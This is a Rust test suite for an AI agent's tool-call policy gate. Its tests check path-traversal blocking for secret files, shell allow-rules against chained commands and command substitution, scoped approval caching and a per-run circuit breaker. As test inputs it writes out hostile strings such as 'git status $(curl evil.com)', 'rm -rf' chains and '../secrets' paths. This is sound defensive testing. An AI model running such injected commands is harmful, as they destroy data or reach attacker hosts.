#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

use rago_core::ToolCapability;
use rago_security::{
    ApprovalScope, CircuitBreaker, PolicyAction, PolicyDecision, PolicyGate, SessionApprovalCache,
    normalize_policy_path, split_shell_segments,
};
use serde_json::json;

#[test]
fn s13_path_normalization_blocks_dot_slash_and_traversal_bypass() {
    assert_eq!(normalize_policy_path("./secrets/a"), "secrets/a");
    assert_eq!(normalize_policy_path("foo/../secrets/a"), "secrets/a");
    assert_eq!(
        normalize_policy_path(".\\secrets\\api.key"),
        "secrets/api.key"
    );

    let gate = PolicyGate::from_toml_str(
        r#"
default_decision = "allow"
[[rules]]
id = "deny_secrets"
decision = "deny"
path_globs = ["secrets/**"]
reason = "secret files forbidden"
"#,
    )
    .unwrap();

    for bypass in ["./secrets/a", "sub/../secrets/a", "secrets//token.txt"] {
        let action = PolicyAction::from_tool_call(
            "read_file",
            vec![ToolCapability::ReadFs],
            &json!({"path": bypass}),
        );
        let eval = gate.evaluate(&action, None);
        assert_eq!(
            eval.decision,
            PolicyDecision::Deny,
            "path '{bypass}' must NOT bypass secrets/**"
        );
    }
}

#[test]
fn s13_shell_allow_rule_cannot_be_bypassed_by_compound_commands_or_substitution() {
    let parsed = split_shell_segments("git status; rm -rf /tmp/x");
    assert_eq!(parsed.segments, vec!["git status", "rm -rf /tmp/x"]);
    assert!(!parsed.has_command_substitution);

    let sub = split_shell_segments("git status $(curl evil.com)");
    assert!(sub.has_command_substitution);
    assert!(sub.segments.iter().any(|s| s == "curl evil.com"));

    let gate = PolicyGate::from_toml_str(
        r#"
default_decision = "ask"
[[rules]]
id = "allow_git_status"
decision = "allow"
tools = ["exec_command"]
command_patterns = ["git status"]
reason = "safe git status"
"#,
    )
    .unwrap();

    // Pure allowed command -> Allow
    let safe = PolicyAction::from_tool_call(
        "exec_command",
        vec![ToolCapability::ExecShell],
        &json!({"command": "git status --short"}),
    );
    assert_eq!(gate.evaluate(&safe, None).decision, PolicyDecision::Allow);

    // Chained command -> MUST NOT match Allow!
    let chained = PolicyAction::from_tool_call(
        "exec_command",
        vec![ToolCapability::ExecShell],
        &json!({"command": "git status; rm -rf /tmp/x"}),
    );
    assert_eq!(gate.evaluate(&chained, None).decision, PolicyDecision::Ask);

    // Command substitution -> MUST NOT match Allow!
    let subst = PolicyAction::from_tool_call(
        "exec_command",
        vec![ToolCapability::ExecShell],
        &json!({"command": "git status $(rm -rf /tmp/x)"}),
    );
    assert_eq!(gate.evaluate(&subst, None).decision, PolicyDecision::Ask);

    // Prefix collision -> MUST NOT match Allow!
    let prefix = PolicyAction::from_tool_call(
        "exec_command",
        vec![ToolCapability::ExecShell],
        &json!({"command": "git status_evil"}),
    );
    assert_eq!(gate.evaluate(&prefix, None).decision, PolicyDecision::Ask);
}

#[test]
fn s8_session_approval_cache_is_scoped_by_tenant_subject_session_and_command() {
    let gate = PolicyGate::ask_all();
    let cache = SessionApprovalCache::new();

    let scope_a = ApprovalScope {
        tenant_id: "tenant_a".to_string(),
        subject_id: Some("alice".to_string()),
        session_id: "sess_1".to_string(),
    };
    let scope_b = ApprovalScope {
        tenant_id: "tenant_b".to_string(),
        subject_id: Some("bob".to_string()),
        session_id: "sess_1".to_string(),
    };

    let ls_a = PolicyAction::from_tool_call(
        "exec_command",
        vec![ToolCapability::ExecShell],
        &json!({"command": "ls"}),
    )
    .with_scope(scope_a.clone());

    cache.approve(ls_a.approval_cache_key());

    // Same tenant, subject, session, and command -> Allow via cache
    assert_eq!(
        gate.evaluate(&ls_a, Some(&cache)).decision,
        PolicyDecision::Allow
    );

    // Same user & session, DIFFERENT command -> STILL Ask!
    let rm_a = PolicyAction::from_tool_call(
        "exec_command",
        vec![ToolCapability::ExecShell],
        &json!({"command": "rm -rf build"}),
    )
    .with_scope(scope_a);
    assert_eq!(
        gate.evaluate(&rm_a, Some(&cache)).decision,
        PolicyDecision::Ask
    );

    // DIFFERENT tenant, same command -> STILL Ask!
    let ls_b = PolicyAction::from_tool_call(
        "exec_command",
        vec![ToolCapability::ExecShell],
        &json!({"command": "ls"}),
    )
    .with_scope(scope_b);
    assert_eq!(
        gate.evaluate(&ls_b, Some(&cache)).decision,
        PolicyDecision::Ask
    );
}

#[test]
fn issue33_circuit_breaker_isolates_concurrent_runs() {
    let cb = CircuitBreaker::new(2, 5);
    let args = json!({"path": "README.md"});

    // 4 different users/runs invoke the identical tool call -> none should trip!
    for i in 1..=4 {
        let run_id = format!("run_user_{i}");
        cb.check_call_for_run(&run_id, "read_file", &args).unwrap();
        cb.check_call_for_run(&run_id, "read_file", &args).unwrap();
    }

    // Only a 3rd identical call WITHIN the same run trips the breaker.
    assert!(
        cb.check_call_for_run("run_user_1", "read_file", &args)
            .is_err()
    );
    // Other runs remain unaffected.
    cb.clear_run("run_user_1");
    cb.check_call_for_run("run_user_1", "read_file", &args)
        .unwrap();
}
